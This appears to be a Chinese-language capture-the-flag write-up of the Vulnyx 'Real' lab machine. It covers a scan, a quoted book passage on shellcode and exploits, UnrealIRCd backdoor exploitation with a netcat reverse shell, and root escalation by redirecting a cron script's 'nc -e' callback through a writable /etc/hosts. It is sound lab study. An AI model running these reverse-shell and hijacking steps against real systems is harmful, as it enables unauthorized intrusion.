---
date: 2024-11-11T21:56:29+08:00
title : 'Vulnyx-Real'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
# Nmap 7.94SVN scan initiated Mon Nov 11 09:06:21 2024 as: /usr/lib/nmap/nmap --privileged -sT -sV -O -sC -p 22,80,6667,6697,8067 -o nmapscan/nmap_tcp 192.168.31.130

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|   2048 db:28:2b:ab:63:2a:0e:d5:ea:18:8d:2f:6d:8c:45:2d (RSA)
|   256 cd:a1:c3:2e:20:f0:f3:f6:d3:9b:27:8e:9a:2d:26:11 (ECDSA)
|_  256 db:98:69:a5:8b:bd:05:86:16:3d:9c:8b:30:7b:a3:6c (ED25519)
80/tcp   open  http    Apache httpd 2.4.38 ((Debian))
|_http-server-header: Apache/2.4.38 (Debian)
|_http-title: Apache2 Debian Default Page: It works
6667/tcp open  irc     UnrealIRCd (Admin email example@example.com)
6697/tcp open  irc     UnrealIRCd
8067/tcp open  irc     UnrealIRCd

$ gobuster dir -u 'http://192.168.31.130/' --wordlist=/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/.html                (Status: 403) [Size: 279]
/.php                 (Status: 403) [Size: 279]
/index.html           (Status: 200) [Size: 10701]
/.php                 (Status: 403) [Size: 279]
/.html                (Status: 403) [Size: 279]
/server-status        (Status: 403) [Size: 279]

payload
```

payload，中文“有效载荷”，指成功exploit之后，真正在目标系统执行的代码或指令

shellcode，是payload的一种，由于其建立正向/反向shell二得名。

引用《0day安全软件漏洞分析技术》

1996 年,Aleph One 在 Underground 发表了著名论文 Smashing the Stack for Fun and Profit, 其中详细描述了 Linux 系统中栈的结构和如何利用基于栈的缓冲区溢出。在这篇具有划时代意义的论文中,Aleph One 演示了如何向进程中植入一段用于获得 shell 的代码,并在论文中称这段被植入进程的代码为“shellcode” 。

后来人们干脆统一用 shellcode 这个专用术语来通称缓冲区溢出攻击中植入进程的代码。这段代码可以是出于恶作剧目的的弹出一个消息框, 也可以是出于攻击目的的删改重要文件、 窃取数据、上传木马病毒并运行,甚至是出于破坏目的的格式化硬盘等。请注意本章讨论的 shellcode 是这种广义上的植入进程的代码,而不是狭义上的仅仅用来获得 shell 的代码。

shellcode 往往需要用汇编语言编写,并转换成二进制机器码,其内容和长度经常还会受到很多苛刻限制,故开发和调试的难度很高。

在技术文献中,我们还会经常看到另一个术语——exploit。

植入代码之前需要做大量的调试工作,例如,弄清楚程序有几个输入点,这些输入将最终会当作哪个函数的第几个参数读入到内存的哪一个区域,哪一个输入会造成栈溢出,在复制到栈区的时候对这些数据有没有额外的限制等。 调试之后还要计算函数返回地址距离缓冲区的偏移并淹没之,选择指令的地址,最终制作出一个有攻击效果的“承载”着 shellcode 的输入字符串。这个代码植入的过程就是漏洞利用,也就是 exploit。

exploit 一般以一段代码的形式出现, 用于生成攻击性的网络数据包或者其他形式的攻击性输入。exploit 的核心是淹没返回地址, 劫持进程的控制权, 之后跳转去执行 shellcode。 与 shellcode 具有一定的通用性不同,exploit 往往是针对特定漏洞而言的。

其实,漏洞利用的过程就好像一枚导弹飞向目标的过程。导弹的设计者关注的是怎样计算飞行路线,锁定目标,最终把弹头精确地运载到目的地并引爆,而并不关心所承载的弹头到底是用来在地上砸一个坑的铅球, 还是用来毁灭一个国家的核弹头; 这就如同 exploit 关心的是怎样淹没返回地址, 获得进程控制权, 把 EIP 传递给 shellcode 让其得到执行并发挥作用, 而不关心 shellcode 到底是弹出一个消息框的恶作剧, 还是用于格式化对方硬盘的穷凶极恶的代码

随着现代化软件开发技术的发展,模块化、封装、代码重用等思想在漏洞利用技术中也得以体现。试想如果仿照武器的设计思想,分开设计导弹和弹头,将各自的技术细节封装起来, 使用标准化的接口, 漏洞利用的过程是不是会更容易些呢?其实在第 4 章中将介绍到的通用漏洞测试平台 Metasploit 就是利用了这种观点。Metasploit 通过规范化 exploit 和 shellcode 之间的接口把漏洞利用的过程封装成易用的模块, 大大减少了 expliot 开发过程中的重复工作, 深刻体现了代码重用和模块化、结构化的思想。在这个平台中:

(1) 所有的 exploit 都使用漏洞名称来命名, 里边包含有这个漏洞的函数返回地址, 所使用的跳转指令地址等关键信息。

(2)将常用的 shellcode(例如,用于绑定端口反向连接、执行任意命令等)封装成一个个通用的模块,可以轻易地与任意漏洞的 exploit 进行组合。

的

```text
https://github.com/Ranger11Danger/UnrealIRCd-3.2.8.1-Backdoor/tree/master

$ git clone https://github.com/Ranger11Danger/UnrealIRCd-3.2.8.1-Backdoor.git

$ vim expoilt.py
# Sets the local ip and port (address and port to listen on)
local_ip = '192.168.31.230'  # CHANGE THIS
local_port = '1234'  # CHANGE THIS

$ python exploit.py -payload netcat 192.168.31.130 6667
Exploit sent successfully!

$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.31.230] from (UNKNOWN) [192.168.31.130] 34012
id
uid=1000(server) gid=1000(server) groups=1000(server)

server@real:~$ ls -la
total 36
drwx------ 4 server server 4096 May  3  2023 .
drwxr-xr-x 3 root   root   4096 Aug  8  2020 ..
lrwxrwxrwx 1 root   root      9 Aug  8  2020 .bash_history -> /dev/null
-rw------- 1 server server  220 Aug  8  2020 .bash_logout
-rw------- 1 server server 3526 Aug  8  2020 .bashrc
drwx------ 3 server server 4096 Aug  8  2020 irc
drwx------ 3 server server 4096 Aug  8  2020 .local
-rw------- 1 server server  807 Aug  8  2020 .profile
-rw------- 1 server server   66 Aug  8  2020 .selected_editor
-r-------- 1 server server   33 May  3  2023 user.txt
server@real:~$ cat user.txt
3b7fb7c1c8737a5c67dc513657e3efb3
```

这里我使用ssh-keygen使用ssh来连接这个机器

```text
server@real:~$ cat /opt/task
#!/bin/bash

domain='shelly.real.nyx'

function check(){

        timeout 1 bash -c "/usr/bin/ping -c 1 $domain" > /dev/null 2>&1
    if [ "$(echo $?)" == "0" ]; then
        /usr/bin/nohup nc -e /usr/bin/sh $domain 65000
        exit 0
    else
        exit 1
    fi
}

check
```

我们可以知道如果ping通了这个地址就会去连接

```text
server@real:~$ find / -writable 2>/dev/null | grep -v -i -E 'proc|sys|dev|run' | grep hosts
/etc/hosts
```

我们可以来修改 /etc/hosts

这个机子不让用sed，那就vi去改

```text
server@real:~$ vi /etc/hosts
192.168.31.230     shelly.real.nyx

server@real:~$ ping shelly.real.nyx
PING shelly.real.nyx (192.168.31.230) 56(84) bytes of data.
64 bytes from shelly.real.nyx (192.168.31.230): icmp_seq=1 ttl=64 time=0.333 ms
64 bytes from shelly.real.nyx (192.168.31.230): icmp_seq=2 ttl=64 time=0.824 ms
^C
--- shelly.real.nyx ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 2ms
rtt min/avg/max/mdev = 0.333/0.578/0.824/0.246 ms
```

确认一下写入正确了吗

```text
$ nc -lvnp 65000
listening on [any] 65000 ...
connect to [192.168.31.230] from (UNKNOWN) [192.168.31.130] 42776
id
uid=0(root) gid=0(root) groups=0(root)

root@real:~# cat root.txt
593ba7e2d1e66b12e1488d6ea30c8787
```
